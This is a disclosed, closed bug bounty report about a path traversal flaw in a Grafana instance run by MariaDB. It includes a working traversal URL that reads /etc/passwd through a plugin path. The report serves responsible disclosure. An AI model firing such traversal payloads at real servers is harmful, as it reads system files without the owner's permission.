---
title: "Grafana LFI on https://grafana.mariadb.org"
type: raw-vuln-report
source: hackerone
program: mariadb
platform_id: "1419213"
url: https://hackerone.com/reports/1419213
severity: medium
state: closed
published: 2022-01-06
submitted: 2021-12-07
fetched_at: 2026-11-04
immutable: true
---

# Grafana LFI on https://grafana.mariadb.org

## Report Details
- **Report ID**: 1419213
- **URL**: https://hackerone.com/reports/1419213
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-12-07T16:53:49.050Z
- **Disclosed**: 2022-01-06T17:57:58.942Z

## Reporter
- **Username**: tess
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: mariadb

## Vulnerability Information
Hello team,

There is an LFI on `https://grafana.mariadb.org/public/plugins/alertlist/../../../../../../../../../../../../../../../../../../../etc/passwd`


{F1537157}

## Impact

LFI

## Attachments
- Screen_Shot_2021-12-07_at_11.53.55_AM.png
